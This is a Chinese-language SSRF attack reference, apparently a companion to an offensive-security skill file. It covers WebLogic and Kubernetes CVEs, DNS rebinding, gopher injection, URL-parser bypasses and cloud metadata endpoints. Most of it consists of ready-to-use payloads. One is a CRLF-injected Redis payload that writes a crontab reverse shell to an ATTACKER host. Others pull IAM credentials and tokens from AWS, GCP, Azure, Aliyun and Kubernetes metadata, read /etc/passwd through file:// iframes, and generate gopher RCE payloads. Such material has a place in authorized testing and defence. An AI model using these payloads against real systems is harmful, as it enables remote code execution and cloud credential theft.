# SSRF — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含额外的 CVE 案例研究、高级绕过技术与串联场景。

---

## 1. CVE 案例：WebLogic SSRF（CVE-2014-4210）

WebLogic 的 UDDI Explorer 组件通过 `operator` 参数暴露 SSRF：

```
GET /uddiexplorer/SearchPublicRegistries.jsp?operator=http://127.0.0.1:7001&rdoSearch=name&txtSearchname=test&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search
```

**利用链 — SSRF → Redis → RCE**：

```bash
# Step 1: Port scan internal network via SSRF
# Open port: fast response / "could not connect" error
# Closed port: timeout / different error

# Step 2: Hit internal Redis (6379) via SSRF with crafted payload
operator=http://INTERNAL_REDIS_IP:6379/test%0D%0A%0D%0Aset%201%20%22%0A%0A%2A%2F1%20%2A%20%2A%20%2A%20%2A%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FATTACKER%2F4444%200%3E%261%0A%0A%22%0D%0Aconfig%20set%20dir%20%2Fvar%2Fspool%2Fcron%2F%0D%0Aconfig%20set%20dbfilename%20root%0D%0Asave%0D%0A

# URL-decoded: sends Redis commands via CRLF injection in HTTP request
# Writes crontab reverse shell
```

---

## 2. DNS Rebinding — 深度剖析

DNS rebinding 利用 DNS 解析与实际请求之间的时间差：

```
Step 1: Victim server resolves attacker.com → gets 1.2.3.4 (legitimate IP)
Step 2: Server validates: "1.2.3.4 is not internal → allowed"
Step 3: DNS TTL expires (or attacker uses TTL=0)
Step 4: Server makes actual request → resolves attacker.com again → gets 169.254.169.254
Step 5: Request goes to metadata endpoint → SSRF achieved
```

### 工具与服务

```text
# rbndr.us — automatic DNS rebinding service:
# Responds with IP A first, IP B second
http://7f000001.a]1b3c4d5.rbndr.us/
# Returns 127.0.0.1 and 1.2.3.4 alternately

# singularity — DNS rebinding attack framework:
# https://github.com/nccgroup/singularity

# Custom NS: set up authoritative DNS with TTL=0 and rotating A records
```

### 绕过场景

| 防御 | DNS Rebinding 绕过 |
|---|---|
| 在 DNS 解析时做 IP 黑名单检查 | TTL=0：解析返回安全 IP → 通过检查 → 再次解析返回内网 IP |
| 单次 DNS 查询被缓存 | 使用竞态：并行请求，一个解析到外部，另一个解析到内部 |
| 应用固定 DNS 结果 | 并非所有 HTTP 库都会固定；有些会在重定向时重新解析 |

---

## 3. CVE 案例：Kubernetes SSRF（CVE-2020-8555 / CVE-2020-8562）

**CVE-2020-8555**：Kubernetes kube-controller-manager 的卷处理在创建带 `glusterfs` 或 `quobyte` provisioner 的 StorageClass 时允许 SSRF。控制器会向攻击者控制的端点发起 HTTP 请求。

**CVE-2020-8562**（修复的绕过）：该修复拦截了直接内网 IP 访问，但可经由 DNS rebinding 绕过 — 攻击者的 DNS 在校验期间解析到外部 IP，而在实际请求期间解析到内网 IP。

---

## 4. 通过 PDF/截图生成器的 SSRF

从 HTML 生成 PDF 或对 URL 截图的应用是高价值 SSRF 目标：

```html
<!-- If HTML input is rendered to PDF: -->
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"></iframe>
<img src="http://internal-service:8080/admin">
<link rel="stylesheet" href="http://169.254.169.254/latest/user-data">
```

**常见工具**：wkhtmltopdf、Chrome headless、Puppeteer、PhantomJS — 全部会跟随重定向并可能访问内网。

---

## 5. SSRF + Gopher 协议 — 完整 TCP 注入

Gopher 协议允许发送任意 TCP 数据。结合 SSRF，可与任何 TCP 服务交互：

```text
# SMTP — send email:
gopher://127.0.0.1:25/_EHLO%20attacker%0D%0AMAIL%20FROM:...

# MySQL — execute query (no password):
gopher://127.0.0.1:3306/_[MYSQL_PACKET]

# FastCGI/PHP-FPM — execute PHP:
gopher://127.0.0.1:9000/_[FASTCGI_PACKET]

# Tool: Gopherus generates gopher payloads for various services:
python3 gopherus.py --exploit mysql
python3 gopherus.py --exploit fastcgi
python3 gopherus.py --exploit redis
```

---

## 6. 通过 URL 解析器混淆的过滤器绕过

不同 URL 解析器对什么构成 "host" 存在分歧：

```text
# These may bypass host validation:
http://evil.com#@trusted.com/         # Fragment vs authority confusion
http://trusted.com\@evil.com/         # Backslash as path separator
http://trusted.com%00@evil.com/       # Null byte truncation
http://evil.com%23@trusted.com/       # URL-encoded fragment
http://[::ffff:7f00:1]/              # IPv6-mapped IPv4 localhost
http://0x7f.0x00.0x00.0x01/          # Hex octets
http://0177.0.0.1/                   # Octal
```

---

## 7. 扩展云元数据端点

### AWS ECS（容器）

```
http://169.254.170.2/v2/credentials
# Returns temporary IAM role credentials for the ECS task
```

### GCP 详细查询

```
http://metadata.google.internal/computeMetadata/v1/?recursive=true
# Returns ALL metadata in one request (with Metadata-Flavor: Google header)
http://metadata.google.internal/computeMetadata/v1beta1/
# Legacy endpoint — may not require Metadata-Flavor header!
```

### Azure 身份令牌

```
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/
Headers: Metadata: true
# Returns OAuth2 token for Azure management plane
```

### 阿里云（Aliyun）

```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
http://100.100.100.200/latest/meta-data/ram/security-credentials/ROLE_NAME
```

### Kubernetes

```
https://kubernetes.default.svc/api/v1/namespaces/default/secrets
# Service account token at: /var/run/secrets/kubernetes.io/serviceaccount/token
# CA cert at: /var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# kubectl proxy (if running):
http://127.0.0.1:8001/api/v1/namespaces/default/pods
```

### IPv6 元数据变体

```
http://[::ffff:169.254.169.254]/latest/meta-data/
http://[fd00:ec2::254]/latest/meta-data/
# May bypass IPv4-only filters
```

---

## 8. 浏览器端 DNS REBINDING 与无头浏览器攻击

### DNS Rebinding（浏览器端）

```
# Different from server-side SSRF — targets victim's browser:
# 1. Victim visits attacker.com (DNS resolves to attacker IP)
# 2. JavaScript makes request to attacker.com (same-origin)
# 3. DNS TTL expires, re-resolves to 127.0.0.1 or internal IP
# 4. Browser makes same-origin request → hits internal service
# 5. Attacker's JS reads the response (same-origin!)

# Tools:
# - Singularity of Origin (nccgroup/singularity)
# - rbndr.us (simple rebinding service)

# Protection bypasses:
# - 0.0.0.0 resolves to localhost on many systems
# - CNAME to localhost
# - localhost CNAME chains
```

### 无头浏览器 / PDF 生成器攻击

```
# If application uses headless Chrome/Puppeteer/wkhtmltopdf to render user content:

# SSRF via HTML:
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
<img src="http://169.254.169.254/latest/meta-data/">

# Local file read:
<iframe src="file:///etc/passwd"></iframe>
<script>document.write(new XMLHttpRequest())</script>

# If --no-sandbox flag is used → full browser exploit potential

# Remote debugging port (Chrome DevTools Protocol):
# If port 9222 is exposed:
http://127.0.0.1:9222/json → list debugging targets
# Connect via WebSocket → full control of browser tabs
# Read cookies, navigate to arbitrary URLs, execute JS
```
